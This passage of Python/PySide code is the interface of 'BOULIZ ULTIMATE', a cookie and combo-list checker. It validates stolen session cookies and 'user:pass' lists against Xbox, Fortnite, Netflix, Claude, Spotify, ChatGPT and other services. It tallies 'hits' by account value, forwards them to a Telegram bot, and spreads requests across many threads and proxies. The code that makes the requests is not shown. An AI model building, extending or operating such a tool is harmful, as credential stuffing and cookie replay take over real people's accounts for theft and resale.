        central.setAttribute(Qt.WA_TranslucentBackground, True)
        central.setSizePolicy(QSizePolicy.Policy.Expanding, QSizePolicy.Policy.Expanding)
        outer = QHBoxLayout(central)
        outer.setContentsMargins(16, 16, 16, 16)
        outer.setSpacing(0)

        self.shell = QFrame(central)
        self.shell.setObjectName("MainShell")
        self.shell.setSizePolicy(QSizePolicy.Policy.Expanding, QSizePolicy.Policy.Expanding)
        self.shell.setStyleSheet(
            f"QFrame#MainShell {{ background-color: {p['bg_void']}; border: 1.5px solid {p['accent_cyan']}; "
            f"border-radius: 18px; color: {p['text_primary']}; }}"
        )
        self.shell_glow = QGraphicsDropShadowEffect(self.shell)
        self.shell_glow.setBlurRadius(44)
        self.shell_glow.setColor(QColor(f"rgba({p['glow_rgb']}, 110)"))
        self.shell_glow.setOffset(0, 0)
        self.shell.setGraphicsEffect(self.shell_glow)
        outer.addWidget(self.shell)
        self.setCentralWidget(central)

        layout = QHBoxLayout(self.shell)
        layout.setContentsMargins(0, 0, 0, 0)
        layout.setSpacing(0)

        self.sidebar = QFrame(self.shell)
        self.sidebar.setFixedWidth(285)
        self.sidebar.setSizePolicy(QSizePolicy.Policy.Fixed, QSizePolicy.Policy.Expanding)
        self.sidebar.setStyleSheet(
            f"QFrame {{ background-color: {p['bg_panel']}; border-right: 1px solid {p['border']}; "
            f"border-top-left-radius: 18px; border-bottom-left-radius: 18px; }}"
        )
        sb = QVBoxLayout(self.sidebar)
        sb.setContentsMargins(20, 22, 20, 22)
        sb.setSpacing(6)

        brand = QLabel("BOULIZ ULTIMATE")
        brand.setFont(QFont("Segoe UI", 14, QFont.Bold))
        brand.setStyleSheet(f"color: {p['accent_cyan']}; border: none; background: transparent;")
        sb.addWidget(brand)

        cloud_tag = QLabel("CLOUD Â· @boulizcloudd")
        cloud_tag.setFont(QFont("Consolas", 8, QFont.Bold))
        cloud_tag.setStyleSheet(
            f"color: {p['accent_emerald']}; background-color: rgba(0, 255, 136, 0.08); "
            f"border: 1px solid rgba(0, 255, 136, 0.25); border-radius: 6px; padding: 4px 10px;"
        )
        sb.addWidget(cloud_tag)

        self.sidebar_mode_lbl = QLabel("COOKIE CHECKER MODULES")
        self.sidebar_mode_lbl.setFont(QFont("Consolas", 8, QFont.Bold))
        self.sidebar_mode_lbl.setStyleSheet(f"color: {p['text_muted']}; border: none; background: transparent; padding-top: 6px;")
        sb.addWidget(self.sidebar_mode_lbl)

        self.cookie_nav_container = QWidget()
        self.cookie_nav_container.setStyleSheet("background: transparent; border: none;")
        cookie_nav_lay = QVBoxLayout(self.cookie_nav_container)
        cookie_nav_lay.setContentsMargins(0, 0, 0, 0)
        cookie_nav_lay.setSpacing(6)
        for idx, (nav_label, _) in enumerate(self.COOKIE_MODULES):
            btn = QPushButton(nav_label)
            btn.setFixedHeight(38)
            btn.setCursor(Qt.PointingHandCursor)
            btn.setFont(QFont("Segoe UI", 9, QFont.Bold))
            btn.clicked.connect(lambda _checked=False, i=idx: self._select_cookie_module(i))
            cookie_nav_lay.addWidget(btn)
            self.cookie_nav_buttons.append(btn)
        sb.addWidget(self.cookie_nav_container)

        self.combo_nav_container = QWidget()
        self.combo_nav_container.setStyleSheet("background: transparent; border: none;")
        combo_nav_lay = QVBoxLayout(self.combo_nav_container)
        combo_nav_lay.setContentsMargins(0, 0, 0, 0)
        combo_nav_lay.setSpacing(6)
        for idx, (nav_label, _) in enumerate(self.COMBO_MODULES):
            btn = QPushButton(nav_label)
            btn.setFixedHeight(38)
            btn.setCursor(Qt.PointingHandCursor)
            btn.setFont(QFont("Segoe UI", 9, QFont.Bold))
            btn.clicked.connect(lambda _checked=False, i=idx: self._select_combo_module(i))
            combo_nav_lay.addWidget(btn)
            self.combo_nav_buttons.append(btn)
        self.combo_nav_container.hide()
        sb.addWidget(self.combo_nav_container)

        sb.addStretch()

        exit_btn = QPushButton("Exit")
        exit_btn.setFixedHeight(40)
        exit_btn.setCursor(Qt.PointingHandCursor)
        exit_btn.setStyleSheet(
            f"QPushButton {{ background: {p['bg_elevated']}; color: {p['text_muted']}; "
            f"border: 1px solid {p['border']}; border-radius: 8px; font-weight: bold; }} "
            f"QPushButton:hover {{ background: {p['danger']}; color: #ffffff; border-color: {p['danger']}; }}"
        )
        exit_btn.clicked.connect(self.close)
        sb.addWidget(exit_btn)
        layout.addWidget(self.sidebar)

        right_panel = QWidget(self.shell)
        right_panel.setSizePolicy(QSizePolicy.Policy.Expanding, QSizePolicy.Policy.Expanding)
        right_col = QVBoxLayout(right_panel)
        right_col.setContentsMargins(0, 0, 0, 0)
        right_col.setSpacing(0)

        self.header = QFrame(right_panel)
        self.header.setFixedHeight(96)
        self.header.setStyleSheet(f"QFrame {{ border-bottom: 1px solid {p['border']}; background: transparent; }}")
        hdr_layout = QHBoxLayout(self.header)
        hdr_layout.setContentsMargins(32, 10, 28, 10)
        hdr_layout.addStretch(1)

        center_stack = QVBoxLayout()
        center_stack.setSpacing(6)
        center_stack.setAlignment(Qt.AlignCenter)

        mode_bar = QHBoxLayout()
        mode_bar.setSpacing(8)
        mode_bar.setAlignment(Qt.AlignCenter)
        self.btn_mode_cookie = QPushButton("Cookie Checking")
        self.btn_mode_cookie.setFixedSize(155, 32)
        self.btn_mode_cookie.setCursor(Qt.PointingHandCursor)
        self.btn_mode_cookie.setFont(QFont("Segoe UI", 9, QFont.Bold))
        self.btn_mode_cookie.clicked.connect(lambda: self._set_check_mode("Cookie"))

        self.btn_mode_combo = QPushButton("Combo Checking")
        self.btn_mode_combo.setFixedSize(155, 32)
        self.btn_mode_combo.setCursor(Qt.PointingHandCursor)
        self.btn_mode_combo.setFont(QFont("Segoe UI", 9, QFont.Bold))
        self.btn_mode_combo.clicked.connect(lambda: self._set_check_mode("Combo"))

        mode_bar.addWidget(self.btn_mode_cookie)
        mode_bar.addWidget(self.btn_mode_combo)
        center_stack.addLayout(mode_bar)

        self.header_title = QLabel("Xbox & Minecraft Cookie Checker")
        self.header_title.setAlignment(Qt.AlignCenter)
        self.header_title.setFont(QFont("Segoe UI", 13, QFont.Bold))
        self.header_title.setStyleSheet(f"color: {p['text_primary']}; border: none; background: transparent;")
        center_stack.addWidget(self.header_title)
        hdr_layout.addLayout(center_stack)

        right_hdr = QHBoxLayout()
        right_hdr.setAlignment(Qt.AlignRight | Qt.AlignVCenter)
        self.settings_gear_btn = GearIconButton(p["accent_cyan"], p["bg_elevated"], p["border"], self.header)
        self.settings_gear_btn.clicked.connect(self._open_settings_view)
        right_hdr.addWidget(self.settings_gear_btn)
        hdr_layout.addStretch(1)
        hdr_layout.addLayout(right_hdr)
        right_col.addWidget(self.header)

        badge_specs: dict[str, list[tuple[str, str, str]]] = {
            "Xbox & Minecraft": [("Hits", "Hits: 0", p["accent_emerald"]), ("GamePass", "Game Pass: 0", p["accent_cyan"]), ("Minecraft", "Minecraft: 0", p["accent_violet"]), ("Bad", "Bad: 0", p["danger"])],
            "Fortnite": [("Hits", "Hits: 0", p["accent_emerald"]), ("10Plus", "10+ Skins: 0", p["accent_cyan"]), ("1KVB", "1K+ VBucks: 0", p["accent_violet"]), ("OG", "OG: 0", p["accent_amber"]), ("Excl", "Exclusive: 0", "#ff66cc"), ("Bad", "Bad: 0", p["danger"])],
            "Netflix": [("Premium", "Premium: 0", p["accent_emerald"]), ("Standard", "Standard: 0", p["accent_cyan"]), ("Basic", "Basic: 0", p["accent_amber"]), ("Bad", "Bad: 0", p["danger"])],
            "Claude": [("Pro", "Pro: 0", p["accent_emerald"]), ("Free", "Free: 0", p["accent_cyan"]), ("Bad", "Bad: 0", p["danger"])],
            "Spotify": [("Premium", "Premium: 0", p["accent_emerald"]), ("Family", "Family: 0", p["accent_cyan"]), ("Duo", "Duo: 0", p["accent_violet"]), ("Free", "Free: 0", p["accent_amber"]), ("Bad", "Bad: 0", p["danger"])],
            "Prime Video": [("Paid", "Paid: 0", p["accent_emerald"]), ("Free", "Free: 0", p["accent_cyan"]), ("Unknown", "Unknown: 0", p["accent_amber"]), ("Bad", "Bad: 0", p["danger"])],
            "YouTube": [("Premium", "Premium: 0", p["accent_emerald"]), ("Free", "Free: 0", p["accent_cyan"]), ("Invalid", "Invalid: 0", p["accent_amber"]), ("Error", "Error: 0", p["danger"])],
            "ChatGPT": [("Hit", "Hit: 0", p["accent_emerald"]), ("Free", "Free: 0", p["accent_cyan"]), ("Bad", "Bad: 0", p["danger"])],
        }

        self.cookie_stack = QStackedWidget(right_panel)
        self.cookie_stack.setSizePolicy(QSizePolicy.Policy.Expanding, QSizePolicy.Policy.Expanding)
        self.cookie_stack.setStyleSheet("background: transparent; border: none;")
        for _, mod_key in self.COOKIE_MODULES:
            self.cookie_stack.addWidget(self._build_module_page("Cookie", mod_key, badge_specs[mod_key]))

        self.combo_stack = QStackedWidget(right_panel)
        self.combo_stack.setSizePolicy(QSizePolicy.Policy.Expanding, QSizePolicy.Policy.Expanding)
        self.combo_stack.setStyleSheet("background: transparent; border: none;")
        for _, mod_key in self.COMBO_MODULES:
            self.combo_stack.addWidget(self._build_module_page("Combo", mod_key, badge_specs[mod_key]))
        self.combo_stack.hide()

        self.settings_page = self._build_settings_page()
        self.settings_page.hide()

        right_col.addWidget(self.cookie_stack)
        right_col.addWidget(self.combo_stack)
        right_col.addWidget(self.settings_page)
        layout.addWidget(right_panel)
        self._set_check_mode("Cookie")

    def _active_mod_key(self) -> str:
        return self.COMBO_MODULES[self.combo_module_index][1] if self.active_mode == "Combo" else self.COOKIE_MODULES[self.cookie_module_index][1]

    def _sync_workspace_visibility(self):
        if self.settings_active:
            self.cookie_stack.hide()
            self.combo_stack.hide()
            self.settings_page.show()
            if self.cookie_nav_container:
                self.cookie_nav_container.setVisible(self.active_mode == "Cookie")
            if self.combo_nav_container:
                self.combo_nav_container.setVisible(self.active_mode == "Combo")
            self.sidebar_mode_lbl.setText("COMBO CHECKER MODULES" if self.active_mode == "Combo" else "COOKIE CHECKER MODULES")
            self._clear_nav_highlights()
            self._update_header_title()
            return

        self.settings_page.hide()
        if self.active_mode == "Combo":
            self.cookie_stack.hide()
            self.combo_stack.show()
            if self.cookie_nav_container:
                self.cookie_nav_container.hide()
            if self.combo_nav_container:
                self.combo_nav_container.show()
            self.sidebar_mode_lbl.setText("COMBO CHECKER MODULES")
            self.combo_stack.setCurrentIndex(self.combo_module_index)
            self._highlight_nav_list(self.combo_nav_buttons, self.combo_module_index)
        else:
            self.combo_stack.hide()
            self.cookie_stack.show()
            if self.combo_nav_container:
                self.combo_nav_container.hide()
            if self.cookie_nav_container:
                self.cookie_nav_container.show()
            self.sidebar_mode_lbl.setText("COOKIE CHECKER MODULES")
            self.cookie_stack.setCurrentIndex(self.cookie_module_index)
            self._highlight_nav_list(self.cookie_nav_buttons, self.cookie_module_index)
        self._update_header_title()

    def _set_check_mode(self, mode: str):
        self.active_mode = mode
        self.settings_active = False
        self._refresh_mode_buttons()
        self._sync_workspace_visibility()

    def _refresh_mode_buttons(self):
        p = self.palette
        active_css = (
            f"QPushButton {{ background: qlineargradient(x1:0, y1:0, x2:1, y2:0, "
            f"stop:0 {p['accent_cyan']}, stop:1 {p['accent_emerald']}); "
            f"color: {p['bg_void']}; border: none; border-radius: 8px; }}"
        )
        idle_css = (
            f"QPushButton {{ background: {p['bg_elevated']}; color: {p['text_muted']}; "
            f"border: 1px solid {p['border']}; border-radius: 8px; }} "
            f"QPushButton:hover {{ color: {p['text_primary']}; border-color: {p['accent_cyan']}; }}"
        )
        self.btn_mode_cookie.setStyleSheet(active_css if self.active_mode == "Cookie" else idle_css)
        self.btn_mode_combo.setStyleSheet(active_css if self.active_mode == "Combo" else idle_css)

    def _update_header_title(self):
        self.header_title.setText("Settings â€” Layout, Telegram, Threads & Proxies" if self.settings_active else f"{self._active_mod_key()} {self.active_mode} Checker")

    def _highlight_nav_list(self, buttons: list[QPushButton], selected_idx: int):
        p = self.palette
        for idx, btn in enumerate(buttons):
            if idx == selected_idx:
                btn.setStyleSheet(
                    f"QPushButton {{ background: qlineargradient(x1:0, y1:0, x2:1, y2:0, "
                    f"stop:0 rgba({p['glow_rgb']}, 0.22), stop:1 rgba(157, 92, 255, 0.14)); "
                    f"color: {p['accent_cyan']}; border: 1px solid {p['accent_cyan']}; "
                    f"border-radius: 8px; text-align: left; padding-left: 14px; }}"
                )
            else:
                btn.setStyleSheet(
                    f"QPushButton {{ background-color: transparent; color: {p['text_muted']}; "
                    f"border: 1px solid transparent; border-radius: 8px; text-align: left; padding-left: 14px; }} "
                    f"QPushButton:hover {{ background-color: {p['bg_elevated']}; color: {p['text_primary']}; }}"
                )

    def _clear_nav_highlights(self):
        p = self.palette
        for btn in self.cookie_nav_buttons + self.combo_nav_buttons:
            btn.setStyleSheet(
                f"QPushButton {{ background-color: transparent; color: {p['text_muted']}; "
                f"border: 1px solid transparent; border-radius: 8px; text-align: left; padding-left: 14px; }} "
                f"QPushButton:hover {{ background-color: {p['bg_elevated']}; color: {p['text_primary']}; }}"
            )

    def _select_cookie_module(self, index: int):
        self.active_mode, self.settings_active, self.cookie_module_index = "Cookie", False, index
        self._refresh_mode_buttons()
        self._sync_workspace_visibility()

    def _select_combo_module(self, index: int):
        self.active_mode, self.settings_active, self.combo_module_index = "Combo", False, index
        self._refresh_mode_buttons()
        self._sync_workspace_visibility()

    def _open_settings_view(self):
        self.settings_active = True
        self._sync_workspace_visibility()

    def _create_counter_badge(self, text: str, color: str) -> QLabel:
        p = self.palette
        lbl = QLabel(text)
        lbl.setFont(QFont("Segoe UI", 9, QFont.Bold))
        lbl.setStyleSheet(f"QLabel {{ color: {color}; background-color: {p['bg_panel']}; border: 1px solid {color}; border-radius: 8px; padding: 8px 16px; }}")
        lbl.setAlignment(Qt.AlignCenter)
        return lbl

    def _build_module_page(self, mode: str, mod_key: str, badge_items: list[tuple[str, str, str]]) -> QWidget:
        p = self.palette
        slot_key = (mode, mod_key)
        w = QWidget()
        layout = QVBoxLayout(w)
        layout.setContentsMargins(36, 26, 36, 28)
        layout.setSpacing(18)

        controls_layout = QHBoxLayout()
        controls_layout.setSpacing(10)
        path_input = QLineEdit()
        path_input.setPlaceholderText(f"Select {mod_key} combo .txt file (user:pass / email:pass)..." if mode == "Combo" else f"Select {mod_key} cookie folder or file (.txt / .json)...")
        path_input.setFixedHeight(42)
        path_input.setStyleSheet(f"QLineEdit {{ background-color: {p['bg_elevated']}; color: {p['text_primary']}; border: 1px solid {p['border']}; border-radius: 8px; padding: 0 14px; }}")
        controls_layout.addWidget(path_input)
        self.module_inputs[slot_key] = path_input

        btn_browse = QPushButton("Browse")
        btn_browse.setFixedSize(100, 42)
        btn_browse.setFont(QFont("Segoe UI", 9, QFont.Bold))
        btn_browse.setStyleSheet(f"QPushButton {{ background-color: {p['bg_elevated']}; color: {p['text_primary']}; border: 1px solid {p['border']}; border-radius: 8px; }} QPushButton:hover {{ border-color: {p['accent_cyan']}; color: {p['accent_cyan']}; }}")
        btn_browse.clicked.connect(lambda _c=False, m=mode, k=mod_key: self._browse_module_path(m, k))
        controls_layout.addWidget(btn_browse)

        btn_start = QPushButton("Start Checking")
        btn_start.setFixedSize(145, 42)
        btn_start.setFont(QFont("Segoe UI", 9, QFont.Bold))
        btn_start.setStyleSheet(f"QPushButton {{ background-color: {p['accent_emerald']}; color: {p['bg_void']}; border: none; border-radius: 8px; font-weight: bold; }}")
        btn_start.clicked.connect(lambda _c=False, m=mode, k=mod_key: self._start_module_checker(m, k))
        controls_layout.addWidget(btn_start)
        self.module_start_btns[slot_key] = btn_start

        btn_stop = QPushButton("Stop")
        btn_stop.setFixedSize(100, 42)
        btn_stop.setFont(QFont("Segoe UI", 9, QFont.Bold))
        btn_stop.setEnabled(False)
        btn_stop.setStyleSheet(f"QPushButton {{ background-color: #26121a; color: {p['danger']}; border: 1px solid {p['danger']}; border-radius: 8px; }} QPushButton:disabled {{ background-color: {p['bg_elevated']}; color: {p['text_muted']}; border: none; }}")
        btn_stop.clicked.connect(lambda _c=False, m=mode, k=mod_key: self._stop_module_checker(m, k))
        controls_layout.addWidget(btn_stop)
        self.module_stop_btns[slot_key] = btn_stop
        layout.addLayout(controls_layout)

        counters_layout = QHBoxLayout()
        counters_layout.setSpacing(12)
        badge_map: dict[str, QLabel] = {}
        for stat_key, init_text, col in badge_items:
            badge = self._create_counter_badge(init_text, col)
            counters_layout.addWidget(badge)
            badge_map[stat_key] = badge
        counters_layout.addStretch()
        layout.addLayout(counters_layout)
        self.module_badges[slot_key] = badge_map

        log_box = QTextEdit()
        log_box.setReadOnly(True)
        log_box.setSizePolicy(QSizePolicy.Policy.Expanding, QSizePolicy.Policy.Expanding)
        log_box.setFont(QFont("Consolas", 10))
        log_box.setStyleSheet(f"QTextEdit {{ background-color: {p['bg_panel']}; color: {p['accent_emerald']}; border: 1px solid {p['border']}; border-radius: 10px; padding: 14px; }}")
        layout.addWidget(log_box)
        self.module_logs[slot_key] = log_box
        return w

    def _browse_module_path(self, mode: str, mod_key: str):
        slot_key = (mode, mod_key)
        if mode == "Combo":
            path, _ = QFileDialog.getOpenFileName(self, f"Select {mod_key} Combo File", "", "Text Files (*.txt);;All Files (*.*)")
        else:
            path = QFileDialog.getExistingDirectory(self, f"Select {mod_key} Cookie Folder")
            if not path:
                path, _ = QFileDialog.getOpenFileName(self, f"Select {mod_key} Cookie File", "", "Cookie Files (*.txt *.json);;All Files (*.*)")
        if path:
            self.module_inputs[slot_key].setText(path)

    def _reset_module_badges(self, slot_key: tuple[str, str]):
        label_prefixes = {
            "Hits": "Hits", "GamePass": "Game Pass", "Minecraft": "Minecraft", "10Plus": "10+ Skins",
            "1KVB": "1K+ VBucks", "OG": "OG", "Excl": "Exclusive", "Premium": "Premium", "Standard": "Standard",
            "Basic": "Basic", "Pro": "Pro", "Family": "Family", "Duo": "Duo", "Paid": "Paid", "Free": "Free",
            "Unknown": "Unknown", "Invalid": "Invalid", "Error": "Error", "Hit": "Hit", "Bad": "Bad",
        }
        for k, lbl in self.module_badges.get(slot_key, {}).items():
            lbl.setText(f"{label_prefixes.get(k, k)}: 0")

    @Slot(dict)
    def _update_module_badges(self, slot_key: tuple[str, str], stats: dict):
        label_prefixes = {
            "Hits": "Hits", "GamePass": "Game Pass", "Minecraft": "Minecraft", "10Plus": "10+ Skins",
            "1KVB": "1K+ VBucks", "OG": "OG", "Excl": "Exclusive", "Premium": "Premium", "Standard": "Standard",
            "Basic": "Basic", "Pro": "Pro", "Family": "Family", "Duo": "Duo", "Paid": "Paid", "Free": "Free",
            "Unknown": "Unknown", "Invalid": "Invalid", "Error": "Error", "Hit": "Hit", "Bad": "Bad",
        }
        badge_map = self.module_badges.get(slot_key, {})
        for k, val in stats.items():
            if k in badge_map:
                badge_map[k].setText(f"{label_prefixes.get(k, k)}: {val}")

    def _start_module_checker(self, mode: str, mod_key: str):
        slot_key = (mode, mod_key)
        path = self.module_inputs[slot_key].text().strip()
        log_widget = self.module_logs[slot_key]
        if mode == "Combo" and (not path or not os.path.isfile(path)):
            log_widget.append("[-] Please select a valid combo .txt file first.")
            return
        if mode != "Combo" and (not path or not os.path.exists(path)):
            log_widget.append("[-] Please select a valid cookie folder or file first.")
            return
        if slot_key in self.active_workers and self.active_workers[slot_key].isRunning():
            log_widget.append("[!] Checker is already running for this module.")
            return
        cfg = load_config()
        log_widget.clear()
        self._reset_module_badges(slot_key)
        self.module_start_btns[slot_key].setEnabled(False)
        self.module_stop_btns[slot_key].setEnabled(True)
        worker = ModuleRunnerWorker(mode, mod_key, path, int(cfg.get("threads", 30)), cfg)
        worker.log_signal.connect(log_widget.append)
        worker.stats_signal.connect(lambda st, sk=slot_key: self._update_module_badges(sk, st))
        worker.finished_signal.connect(lambda st, sk=slot_key: self._on_module_finished(sk, st))
        self.active_workers[slot_key] = worker
        worker.start()

    def _on_module_finished(self, slot_key: tuple[str, str], _stats: dict):
        if slot_key in self.module_start_btns:
            self.module_start_btns[slot_key].setEnabled(True)
        if slot_key in self.module_stop_btns:
            self.module_stop_btns[slot_key].setEnabled(False)

    def _stop_module_checker(self, mode: str, mod_key: str):
        slot_key = (mode, mod_key)
        self.module_logs[slot_key].append("[!] Stop requested.")
        self.module_stop_btns[slot_key].setEnabled(False)
        worker = self.active_workers.get(slot_key)
        if worker and worker.isRunning():
            worker.stop()

    def _section_card(self, title_text: str) -> tuple[QFrame, QVBoxLayout]:
        p = self.palette
        card = QFrame()
        card.setStyleSheet(f"QFrame {{ background-color: {p['bg_panel']}; border: 1px solid {p['border']}; border-radius: 12px; }}")
        lay = QVBoxLayout(card)
        lay.setContentsMargins(24, 20, 24, 20)
        lay.setSpacing(12)
        lbl = QLabel(title_text)
        lbl.setFont(QFont("Segoe UI", 11, QFont.Bold))
        lbl.setStyleSheet(f"color: {p['accent_cyan']}; border: none; background: transparent;")
        lay.addWidget(lbl)
        return card, lay

    def _build_settings_page(self) -> QWidget:
        p = self.palette
        cfg = self.config_data
        scroll = QScrollArea()
        scroll.setWidgetResizable(True)
        scroll.setFrameShape(QFrame.NoFrame)
        scroll.setStyleSheet("QScrollArea { background: transparent; border: none; }")
        container = QWidget()
        container.setStyleSheet("background: transparent;")
        layout = QVBoxLayout(container)
        layout.setContentsMargins(36, 24, 36, 36)
        layout.setSpacing(18)

        theme_card, theme_lay = self._section_card("1. Checker Color Layout")
        theme_row = QHBoxLayout()
        theme_row.setSpacing(12)
        self.theme_combo = QComboBox()
        self.theme_combo.addItems(list(THEMES.keys()))
        self.theme_combo.setCurrentText(cfg.get("theme", "Cyber Cyan"))
        self.theme_combo.setFixedHeight(40)
        self.theme_combo.setFont(QFont("Segoe UI", 10, QFont.Bold))
        self.theme_combo.setStyleSheet(f"QComboBox {{ background-color: {p['bg_elevated']}; color: {p['text_primary']}; border: 1px solid {p['border']}; border-radius: 8px; padding: 0 14px; }}")
        self.theme_combo.currentTextChanged.connect(self._apply_theme_change)
        theme_row.addWidget(self.theme_combo)
        theme_row.addStretch()
        theme_lay.addLayout(theme_row)
        layout.addWidget(theme_card)

        tg_card, tg_lay = self._section_card("2. Telegram Bot Hits Sender")
        self.tg_enabled_cb = QCheckBox("Enable Telegram Bot Hit Dispatch")
        self.tg_enabled_cb.setChecked(bool(cfg.get("user_tg_enabled", False)))
        self.tg_enabled_cb.setFont(QFont("Segoe UI", 10, QFont.Bold))
        self.tg_enabled_cb.setStyleSheet(f"color: {p['text_primary']}; border: none; background: transparent;")
        tg_lay.addWidget(self.tg_enabled_cb)

        tg_inputs = QHBoxLayout()
        tg_inputs.setSpacing(10)
        self.tg_token_input = QLineEdit()
        self.tg_token_input.setPlaceholderText("Bot Token (e.g. 123456:ABC-DEF...)")
        self.tg_token_input.setText(cfg.get("user_tg_token", ""))
        self.tg_token_input.setFixedHeight(40)
        self.tg_token_input.setFont(QFont("Consolas", 9))
        self.tg_token_input.setStyleSheet(f"QLineEdit {{ background-color: {p['bg_elevated']}; color: {p['text_primary']}; border: 1px solid {p['border']}; border-radius: 8px; padding: 0 12px; }}")
        self.tg_chat_input = QLineEdit()
        self.tg_chat_input.setPlaceholderText("Chat ID (e.g. -1001234567890)")
        self.tg_chat_input.setText(cfg.get("user_tg_chat_id", ""))
        self.tg_chat_input.setFixedHeight(40)
        self.tg_chat_input.setFont(QFont("Consolas", 9))
        self.tg_chat_input.setStyleSheet(f"QLineEdit {{ background-color: {p['bg_elevated']}; color: {p['text_primary']}; border: 1px solid {p['border']}; border-radius: 8px; padding: 0 12px; }}")
        btn_save_tg = QPushButton("Save Telegram")
        btn_save_tg.setFixedSize(140, 40)
        btn_save_tg.setCursor(Qt.PointingHandCursor)
        btn_save_tg.setFont(QFont("Segoe UI", 9, QFont.Bold))
        btn_save_tg.setStyleSheet(f"QPushButton {{ background-color: {p['accent_cyan']}; color: {p['bg_void']}; border: none; border-radius: 8px; }}")
        btn_save_tg.clicked.connect(self._save_telegram_settings)
        tg_inputs.addWidget(self.tg_token_input)
        tg_inputs.addWidget(self.tg_chat_input)
        tg_inputs.addWidget(btn_save_tg)
        tg_lay.addLayout(tg_inputs)
        layout.addWidget(tg_card)

        thr_card, thr_lay = self._section_card("3. Threads Counter")
        thr_row = QHBoxLayout()
        thr_row.setSpacing(12)
        thr_lbl = QLabel("Worker Threads:")
        thr_lbl.setFont(QFont("Segoe UI", 10))
        thr_lbl.setStyleSheet(f"color: {p['text_primary']}; border: none; background: transparent;")
        self.threads_spin = QSpinBox()
        self.threads_spin.setRange(1, 300)
        self.threads_spin.setValue(int(cfg.get("threads", 30)))
        self.threads_spin.setFixedSize(110, 40)
        self.threads_spin.setFont(QFont("Consolas", 10, QFont.Bold))
        self.threads_spin.setStyleSheet(f"QSpinBox {{ background-color: {p['bg_elevated']}; color: {p['text_primary']}; border: 1px solid {p['border']}; border-radius: 8px; padding: 0 10px; }}")
        btn_save_thr = QPushButton("Save Threads")
        btn_save_thr.setFixedSize(140, 40)
        btn_save_thr.setCursor(Qt.PointingHandCursor)
        btn_save_thr.setFont(QFont("Segoe UI", 9, QFont.Bold))
        btn_save_thr.setStyleSheet(f"QPushButton {{ background-color: {p['accent_emerald']}; color: {p['bg_void']}; border: none; border-radius: 8px; }}")
        btn_save_thr.clicked.connect(self._save_threads_setting)
        thr_row.addWidget(thr_lbl)
        thr_row.addWidget(self.threads_spin)
        thr_row.addWidget(btn_save_thr)
        thr_row.addStretch()
        thr_lay.addLayout(thr_row)
        layout.addWidget(thr_card)

        px_card, px_lay = self._section_card("4. Proxies (HTTPS / SOCKS, Import & Valid Filter)")
        top_px = QHBoxLayout()
        top_px.setSpacing(12)
        self.proxy_enabled_cb = QCheckBox("Use Valid Proxies")
        self.proxy_enabled_cb.setChecked(bool(cfg.get("proxy_enabled", False)))
        self.proxy_enabled_cb.setFont(QFont("Segoe UI", 10, QFont.Bold))
        self.proxy_enabled_cb.setStyleSheet(f"color: {p['text_primary']}; border: none; background: transparent;")
        top_px.addWidget(self.proxy_enabled_cb)

        self.proxy_type_combo = QComboBox()
        self.proxy_type_combo.addItems(["HTTPS", "HTTP", "SOCKS5", "SOCKS4"])
        self.proxy_type_combo.setCurrentText(cfg.get("proxy_type", "HTTPS"))
        self.proxy_type_combo.setFixedSize(130, 38)
        self.proxy_type_combo.setFont(QFont("Consolas", 9, QFont.Bold))
        self.proxy_type_combo.setStyleSheet(f"QComboBox {{ background-color: {p['bg_elevated']}; color: {p['text_primary']}; border: 1px solid {p['border']}; border-radius: 8px; padding: 0 12px; }}")
        top_px.addWidget(self.proxy_type_combo)

        self.proxy_path_input = QLineEdit()
        self.proxy_path_input.setText(cfg.get("proxy_path", "proxy.txt"))
        self.proxy_path_input.setPlaceholderText("Path to proxy list (.txt)...")
        self.proxy_path_input.setFixedHeight(38)
        self.proxy_path_input.setFont(QFont("Consolas", 9))
        self.proxy_path_input.setStyleSheet(f"QLineEdit {{ background-color: {p['bg_elevated']}; color: {p['text_primary']}; border: 1px solid {p['border']}; border-radius: 8px; padding: 0 12px; }}")
        top_px.addWidget(self.proxy_path_input)

        btn_import_px = QPushButton("Import Proxies")
        btn_import_px.setFixedSize(135, 38)
        btn_import_px.setCursor(Qt.PointingHandCursor)
        btn_import_px.setFont(QFont("Segoe UI", 9, QFont.Bold))
        btn_import_px.setStyleSheet(f"QPushButton {{ background-color: {p['bg_elevated']}; color: {p['text_primary']}; border: 1px solid {p['border']}; border-radius: 8px; }} QPushButton:hover {{ border-color: {p['accent_cyan']}; color: {p['accent_cyan']}; }}")
        btn_import_px.clicked.connect(self._import_proxy_file)
        top_px.addWidget(btn_import_px)

        self.btn_check_px = QPushButton("Check & Keep Valid")
        self.btn_check_px.setFixedSize(160, 38)
        self.btn_check_px.setCursor(Qt.PointingHandCursor)
        self.btn_check_px.setFont(QFont("Segoe UI", 9, QFont.Bold))
        self.btn_check_px.setStyleSheet(f"QPushButton {{ background-color: {p['accent_violet']}; color: #ffffff; border: none; border-radius: 8px; }}")
        self.btn_check_px.clicked.connect(self._run_proxy_validation)
        top_px.addWidget(self.btn_check_px)
        px_lay.addLayout(top_px)

        valid_count = len(cfg.get("valid_proxies") or [])
        self.proxy_status_lbl = QLabel(f"Valid Proxies Ready: {valid_count} | Invalid Proxies Excluded")
        self.proxy_status_lbl.setFont(QFont("Consolas", 9, QFont.Bold))
        self.proxy_status_lbl.setStyleSheet(f"color: {p['accent_emerald']}; border: none; background: transparent;")
        px_lay.addWidget(self.proxy_status_lbl)
        layout.addWidget(px_card)

        layout.addStretch()
        scroll.setWidget(container)
        return scroll

    def _apply_theme_change(self, theme_name: str):
        cfg = load_config()
        cfg["theme"] = theme_name
        save_config(cfg)
        self.config_data = cfg
        self.palette = get_palette(cfg)
        p = self.palette
        self.shell.setStyleSheet(f"QFrame#MainShell {{ background-color: {p['bg_void']}; border: 1.5px solid {p['accent_cyan']}; border-radius: 18px; color: {p['text_primary']}; }}")
        self.sidebar.setStyleSheet(f"QFrame {{ background-color: {p['bg_panel']}; border-right: 1px solid {p['border']}; border-top-left-radius: 18px; border-bottom-left-radius: 18px; }}")
        self.header.setStyleSheet(f"QFrame {{ border-bottom: 1px solid {p['border']}; background: transparent; }}")
        self.sidebar_mode_lbl.setStyleSheet(f"color: {p['text_muted']}; border: none; background: transparent; padding-top: 6px;")
        self.settings_gear_btn.set_colors(p["accent_cyan"], p["bg_elevated"], p["border"])
        self._apply_mask_and_glow()
        self._refresh_mode_buttons()
        self._sync_workspace_visibility()

    def _save_telegram_settings(self):
        cfg = load_config()
        cfg["user_tg_enabled"] = bool(self.tg_enabled_cb.isChecked())
        cfg["user_tg_token"] = self.tg_token_input.text().strip()
        cfg["user_tg_chat_id"] = self.tg_chat_input.text().strip()
        save_config(cfg)
        self.config_data = cfg
